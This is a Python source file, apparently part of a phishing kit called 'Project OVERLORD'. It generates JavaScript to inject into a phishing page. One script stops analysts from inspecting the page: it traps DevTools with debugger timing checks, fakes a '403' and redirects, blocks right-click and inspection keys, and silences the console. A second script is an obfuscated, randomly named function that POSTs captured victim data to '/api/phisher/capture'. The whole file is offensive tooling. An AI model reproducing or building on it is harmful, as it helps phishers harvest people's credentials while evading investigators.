import logging
import random
import string
from typing import Dict, Any, List

class WhisperEngine:
    """Project OVERLORD: Whisper-tier Anti-Debugging and Heavy AJAX Obfuscation."""
    
    def __init__(self):
        pass

    def _generate_random_string(self, length: int = 8) -> str:
        return "".join(random.choice(string.ascii_letters) for _ in range(length))

    def generate_anti_debug_script(self) -> str:
        """Generates a script that disrupts DevTools and analysis."""
        return """
<script>
(function() {
    // 1. DevTools Detection & Infinite Debugger
    const checkDevTools = function() {
        const start = performance.now();
        debugger;
        const end = performance.now();
        if (end - start > 100) {
            document.body.innerHTML = "<h1>403 Forbidden</h1><p>Technical analysis detected. Your IP has been logged.</p>";
            window.location.href = "https://www.google.com";
        }
    };
    setInterval(checkDevTools, 1000);

    // 2. Context Menu & Selection Blocking
    document.addEventListener('contextmenu', e => e.preventDefault());
    document.addEventListener('keydown', e => {
        if (e.keyCode === 123 || (e.ctrlKey && e.shiftKey && (e.keyCode === 73 || e.keyCode === 74)) || (e.ctrlKey && e.keyCode === 85)) {
            e.preventDefault();
        }
    });

    // 3. Environment Poisoning
    Object.freeze(navigator);
    window.console.log = function() {};
    window.console.warn = function() {};
    window.console.error = function() {};
})();
</script>
"""

    def apply_ajax_obfuscation(self, html: str) -> str:
        """
        Replaces standard fetch/XHR calls with highly obfuscated wrappers.
        """
        logging.info("[*] Whisper: Applying AJAX obfuscation...")
        
        # Simplified version: Wrap the capture endpoint
        target_endpoint = "/api/phisher/capture"
        obfuscated_name = "dx_" + self._generate_random_string()
        
        # Inject the obfuscated carrier function
        carrier_script = f"""
<script>
window.{obfuscated_name} = function(d) {{
    const k = [104, 116, 116, 112, 115, 58, 47, 47]; // Stub
    fetch("{target_endpoint}", {{
        method: 'POST',
        headers: {{ 'Content-Type': 'application/json' }},
        body: JSON.stringify(d)
    }});
}};
</script>
"""
        # Replace occurrences of clear fetch in HARVESTER_JS logic (if present)
        # For simplicity, we inject this and tell the instrumenter to use it.
        if "</body>" in html:
            html = html.replace("</body>", carrier_script + "</body>")
        else:
            html = html + carrier_script

        return html
